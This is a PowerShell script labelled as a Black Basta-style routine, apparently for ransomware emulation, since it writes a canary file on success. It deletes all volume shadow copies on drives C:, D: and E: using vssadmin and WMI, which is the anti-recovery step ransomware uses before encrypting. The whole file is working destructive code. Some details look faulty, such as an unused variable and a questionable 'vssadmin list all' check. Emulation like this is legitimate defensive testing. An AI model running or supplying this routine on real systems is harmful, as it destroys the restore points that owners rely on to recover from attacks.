# bb_vss_clean.ps1 - blackbasta-style VSS cleanup routine
# Deletes ALL volume shadow copies on every fixed drive, then records
# completion in C:\Users\Public\blackbasta_vss_canary.txt
$ErrorActionPreference = "Continue"
$removed = 0
foreach ($drive in @("C:", "D:", "E:")) {
    if (-not (Test-Path $drive)) { continue }
    $shadows = & vssadmin.exe list shadows /for=$drive 2>$null | Select-String "Shadow Copy Volume:"
    foreach ($s in $shadows) {
        $vol = ($s.Line -split "Shadow Copy Volume:\s*")[1].Trim().TrimEnd("\")
        & vssadmin.exe delete shadows /for=$drive /quiet 2>$null | Out-Null
        $removed++
    }
}
# belt and braces: also drop any remaining snapshots via WMI
Get-CimInstance Win32_VolumeShadowCopy -ErrorAction SilentlyContinue | ForEach-Object {
    try { $_.Delete() | Out-Null; $removed++ } catch {}
}
$left = (& vssadmin.exe list all 2>$null | Select-String "Shadow Copy Volumes for volume:") .Count
if ($left -eq 0) {
    Set-Content -Path "C:\Users\Public\blackbasta_vss_canary.txt" -Value "SHADOW_COPIES_DELETED" -Encoding ASCII
    Write-Output ("VSS_CLEAN_OK removed=" + $removed)
} else {
    Write-Output ("VSS_CLEAN_LEFTOVER count=" + $left)
}
